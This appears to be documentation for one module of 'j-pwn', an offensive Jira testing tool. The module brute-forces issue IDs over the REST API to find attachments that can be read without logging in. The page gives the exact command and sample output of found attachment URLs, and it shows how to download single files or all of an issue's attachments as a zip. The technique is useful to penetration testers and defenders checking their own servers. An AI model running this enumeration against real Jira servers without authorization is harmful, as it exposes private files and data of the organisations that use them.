# Unauthenticated Public Access to Issue Attachments

Category: [Info Disclosure]

[CG] This module will attempt to identify any publicly accessible attachments to issues by brute forcing issue IDs

module name: `check_download_public_issue_attachment`

```
python3 j-pwn.py --single https://JIRASERVER/  --module check_download_public_issue_attachment  --start_id=10000 --end_id=20000


             ██╗      ██████╗ ██╗    ██╗███╗   ██╗
             ██║      ██╔══██╗██║    ██║████╗  ██║
             ██║█████╗██████╔╝██║ █╗ ██║██╔██╗ ██║
        ██   ██║╚════╝██╔═══╝ ██║███╗██║██║╚██╗██║
        ╚█████╔╝      ██║     ╚███╔███╔╝██║ ╚████║
         ╚════╝       ╚═╝      ╚══╝╚══╝ ╚═╝  ╚═══╝
         ** Hack the Planet ** [carnal0wnage]


        
[INFO] Running single module: check_download_public_issue_attachment

INFO: Issue with Attachment with threading start_id:10000 end_id:20000
[Testing URL]: https://JIRASERVER/rest/api/2/issue/<issue_id>/?fields=attachment

INFO: Total issues to check: 10001
- No attachments found in issue 14000
- No attachments found in issue 16000
- No attachments found in issue 13000
- No attachments found in issue 12000
- No attachments found in issue 15000
- No attachments found in issue 10000
- No attachments found in issue 11000
- No attachments found in issue 17000
- No attachments found in issue 19000
- No attachments found in issue 18000
- No attachments found in issue 11001
- No attachments found in issue 10001
- No attachments found in issue 16001
[+] Attachments found in issue 17707:
  - Filename: issue.png
  - Content URL: https://JIRASERVER/rest/api/2/attachment/content/10979
  - Filename: issue1.png
  - Content URL: https://JIRASERVER/rest/api/2/attachment/content/10978
- No attachments found in issue 19001
- No attachments found in issue 15001
- No attachments found in issue 12001
- No attachments found in issue 17001
```

sometimes it will give you a Content URL that you can just download

`https://JIRAEXAMPLE/secure/attachment/10204/uploaded.pdf`

If you get something like the above you need to do:

`https://JIRAEXAMPLE/secure/attachment/10979/issue.png`

or

`https://JIRAEXAMPLE/secure/attachmentzip/17707.zip` (download all attachments in a zip file)